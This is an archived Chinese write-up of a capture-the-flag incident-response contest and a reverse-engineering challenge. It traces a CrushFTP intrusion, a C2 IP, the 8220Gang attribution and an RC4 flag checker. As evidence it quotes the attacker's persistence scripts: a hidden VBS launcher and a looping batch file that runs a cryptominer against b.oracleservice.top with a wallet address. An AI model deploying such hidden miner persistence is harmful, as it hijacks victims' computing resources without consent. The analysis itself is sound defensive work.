---
title: 2025年Solar应急响应公益月赛-5月
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/SolarIncidentResponse202505
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 07-blueteam-defense
tags: []
summary: 利用CrushFTP认证绕过漏洞(CVE-2025-31161)获取服务器权限，通过日志分析提取C2 IP、恶意域名与8220Gang组织线索，并逆向RC4加密算法得到flag。
license: 版权归原作者所有
content_hash: sha256:d21520c24c89a3aa608fad6282db84e6f2d428f4003ec258d8397596d5ade98f
---

> **原文标题**：2025年Solar应急响应公益月赛-5月
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/SolarIncidentResponse202505>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 应急响应

## 攻击者使用什么漏洞获取了服务器的配置文件？

### Challenge

> 某某文化有限公司的运维小王刚刚搭建服务器发现cpu莫名的异常的升高请你帮助小王排查一下服务器
> pass:Ngy@667788
> flag格式为：flag{CVE-2020-12345}

### Solution

![SolarIncidentResponse202505-1](./images/01.webp)

在桌面发现应用`CrushFTP`，搜索发现这篇文章[漏洞预警 | CrushFtp 认证绕过漏洞(CVE-2025-31161) | CTF导航](https://www.ctfiot.com/236353.html)

flag

```
🚩flag{CVE-2025-31161}
```

## 攻击者C2服务器IP是什么？

### Challenge

> flag格式为：flag{123.123.123.123}

### Solution

查看日志，筛选事件ID`5156`

![SolarIncidentResponse202505-2](./images/02.webp)

flag

```
🚩flag{156.238.230.57}
```

## 系统每天晚上系统都会卡卡的帮小明找到问题出在了那？

### Challenge

> flag为配置名称（无空格）
> flag{xxxxx}

### Solution

![SolarIncidentResponse202505-3](./images/03.webp)

flag

```
🚩flag{sqlbackingup}
```

## 恶意域名是什么？

### Challenge

> flag格式为：flag{xxx.xxxxxxxx.xxx}

### Solution

查看`C:\Program Files\Microsoft SQL Server\90\Shared\sqlwsmprovhost.vbs`内容如下：

vbscript

```
1set ws=createobject("wscript.shell")
2ws.Run """sqlwscript.cmd""",0
```

这个脚本创建一个 `WScript.Shell` 对象并使用该对象的 `Run` 方法运行名为 `sqlwscript.cmd` 的批处理文件

查看 `sqlwscript.cmd` 内容如下：

cmd

```cmd
1@echo off
2cd /d "%~dp0"
3:start
4sqlwpr.exe -a rx/0 --url b.oracleservice.top --user 46E9UkTFqALXNh2mSbA7WGDoa2i6h4WVgUgPVdT9ZdtweLRvAhWmbvuY1dhEmfjHbsavKXo3eGf5ZRb4qJzFXLVHGYH4moQ -t 0
5goto start
```

找到域名

flag

```
🚩flag{b.oracleservice.top}
```

## 疑似是什么组织发动的攻击？

### Challenge

> flag格式为：flag{123XXX}（无空格注意大小写）

### Solution

搜索上面的参数`46E9UkTFqALXNh2mSbA7WGDoa2i6h4WVgUgPVdT9ZdtweLRvAhWmbvuY1dhEmfjHbsavKXo3eGf5ZRb4qJzFXLVHGYH4moQ`

![SolarIncidentResponse202505-4](./images/04.webp)

发现组织叫做`8220`，进一步搜索`8220`

![SolarIncidentResponse202505-5](./images/05.webp)

flag

```
🚩flag{8220Gang}
```

# Reverse

## 开源项目

### Challenge

### Solution

在`ConsoleApplication2/ConsoleApplication2.vcxproj`中发现base64编码的字符串

text

```
1JHRhcmdldCA9ICJMSERoMXgxemRJaVZTK2E1cVlKckJQYjBpeHFIVHhkK3VKLzN0Y2tVZE9xRyttbjExM0U9Ijskaz0iRml4ZWRLZXkxMjMhIjskZD1bU3lzdGVtLlRleHQuRW5jb2RpbmddOjpVVEY4LkdldEJ5dGVzKChSZWFkLUhvc3QgIui+k+WFpeWtl+espuS4siIpKTskcz0wLi4yNTU7JGo9MDswLi4yNTV8JXskaj0oJGorJHNbJF9dK1tieXRlXSRrWyRfJSRrLkxlbmd0aF0pJTI1Njskc1skX10sJHNbJGpdPSRzWyRqXSwkc1skX119OyRpPSRqPTA7JHI9QCgpOyRkfCV7JGk9KCRpKzEpJTI1Njskaj0oJGorJHNbJGldKSUyNTY7JHNbJGldLCRzWyRqXT0kc1skal0sJHNbJGldOyRyKz0kXy1ieG9yJHNbKCRzWyRpXSskc1skal0pJTI1Nl19OyBbU3lzdGVtLkNvbnZlcnRdOjpUb0Jhc2U2NFN0cmluZygkcikgLWVxICR0YXJnZXQ=
```

解码得到

text

```
1$target = "LHDh1x1zdIiVS+a5qYJrBPb0ixqHTxd+uJ/3tckUdOqG+mn113E=";$k="FixedKey123!";$d=[System.Text.Encoding]::UTF8.GetBytes((Read-Host "输入字符串"));$s=0..255;$j=0;0..255|%{$j=($j+$s[$_]+[byte]$k[$_%$k.Length])%256;$s[$_],$s[$j]=$s[$j],$s[$_]};$i=$j=0;$r=@();$d|%{$i=($i+1)%256;$j=($j+$s[$i])%256;$s[$i],$s[$j]=$s[$j],$s[$i];$r+=$_-bxor$s[($s[$i]+$s[$j])%256]}; [System.Convert]::ToBase64String($r) -eq $target
```

发现是RC4，密文是`LHDh1x1zdIiVS+a5qYJrBPb0ixqHTxd+uJ/3tckUdOqG+mn113E=`，密钥是`FixedKey123!`

解密得到flag

flag

```
🚩flag{rqweripqwe[rqwe[rjqw[eprjqweprij}
```
